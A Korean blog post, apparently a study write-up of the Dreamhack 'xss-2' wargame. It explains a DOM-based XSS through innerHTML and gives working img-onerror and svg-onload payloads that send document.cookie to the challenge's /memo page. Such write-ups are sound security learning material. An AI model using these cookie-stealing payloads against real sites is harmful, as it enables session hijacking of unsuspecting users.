---
title: "[Dreamhack] xss-2 Write-Up"
date: 2026-12-04 21:16:00 +0900
categories: [CTF / Wargame, Web Hacking]
tags: [dreamhack, web-hacking, xss, dom-xss, study, writeup]
toc: true
---

Dreamhack `xss-2`에서 `vuln.html`의 `innerHTML`로 발생하는 DOM-based XSS를 분석합니다. `<script>` 삽입이 실행되지 않는 이유를 확인하고, 이벤트 핸들러(`onerror` / `onload`)를 이용한 풀이 흐름을 정리했습니다.

## 1. 문제 정보

| 항목 | 내용 |
| :--- | :--- |
| **플랫폼** | Dreamhack |
| **URL** | <https://dreamhack.io/wargame/challenges/268> |
| **분야** | Web Hacking |

---

## 2. 분석

`xss-1`과 달리 `<script>location.href='/memo?memo='+document.cookie;</script>`를 넣어도 봇 페이지에서 아무 반응이 없었다.

- `xss-1`은 서버가 `param`을 받아 응답 HTML에 직접 삽입하지만, `xss-2`는 서버가 `param`을 읽지 않고 고정된 `vuln.html`만 반환한다.
- `vuln.html` 내부 클라이언트 스크립트를 확인해 보면 다음과 같다.

```javascript
// vuln.html
var x = new URLSearchParams(location.search);
document.getElementById('vuln').innerHTML = x.get('param');
```

- `innerHTML`로 삽입된 `<script>` 태그는 DOM에는 들어가지만 실행 플래그가 세워지지 않아 동작하지 않는다.

---

## 3. 익스플로잇 / 풀이

`<script>` 대신 HTML 태그의 **이벤트 핸들러(`onerror`, `onload`)**를 사용한다.

1. **`<img>` + `onerror`**: 존재하지 않는 이미지 경로를 넣어 로드를 강제 실패시키면 `onerror`가 즉시 실행된다.
   ```html
   <img src=xss onerror="location.href='/memo?memo='+document.cookie;">
   ```
2. **`<svg>` + `onload`**: `<svg>` 태그는 삽입 즉시 렌더링을 시도하고 완료 시 `onload`가 실행된다.
   ```html
   <svg onload="location.href='/memo?memo='+document.cookie;">
   ```

---

## 4. 원본 발표자료

[PDF 다운로드](/assets/files/study/dreamhack-xss-2-writeup.pdf)

<iframe src="/assets/files/study/dreamhack-xss-2-writeup.pdf#toolbar=0" width="100%" height="620" style="border: 1px solid var(--border-color); border-radius: 8px;" title="Dreamhack xss-2 Write-Up 발표 자료"></iframe>
